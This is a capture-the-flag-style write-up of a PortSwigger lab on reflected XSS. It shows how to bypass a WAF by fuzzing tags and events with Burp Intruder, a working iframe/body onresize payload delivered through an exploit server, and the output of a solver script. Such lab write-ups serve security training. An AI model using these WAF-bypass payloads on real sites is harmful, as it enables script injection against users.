# Lab: Reflected XSS into HTML context with most tags and attributes blocked

### Instructions

This lab contains a reflected XSS vulnerability in the search functionality but uses a web application firewall (WAF) to protect against common XSS vectors.

To solve the lab, perform a cross-site scripting attack that bypasses the WAF and calls the `print()` function.

Note:

Your solution must not require any user interaction. Manually causing print() to be called in your own browser will not solve the lab.


### Solution

Trying a generic `print()` XSS payload against the search function like:

```html
<img src=1 onerror=print()>
```

We get an error saying:

```
"Tag is not allowed"
```

Let's send this to Burp and use intruder with the list of tags provided by Portswigger at: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

We can use Intruder to discover a workaround here:

```
<body%20§§=1>
```

And kick off the scan.

All other tags result in a 400 error, but `onresize` returns 200.

Let's update our payload to:

```
<iframe src="https://0a4a00c7034f221581737f2e001a00dc.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'>
```

And using the provided exploit server we can click Deliver to victim, which marks the lab as solved.

### Python Solution

See `xss_14.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_14_reflected_xss_into_html_context_with_most_tags_and_attributes_blocked]
└─$ python xss_14.py https://0ae3003304eaa58a835a87370058002b.web-security-academy.net/
[+] Found exploit server: https://exploit-0a2f00c804c4a58b83d3860c019e005a.exploit-server.net
[+] Stored exploit
[+] Lab solved!
```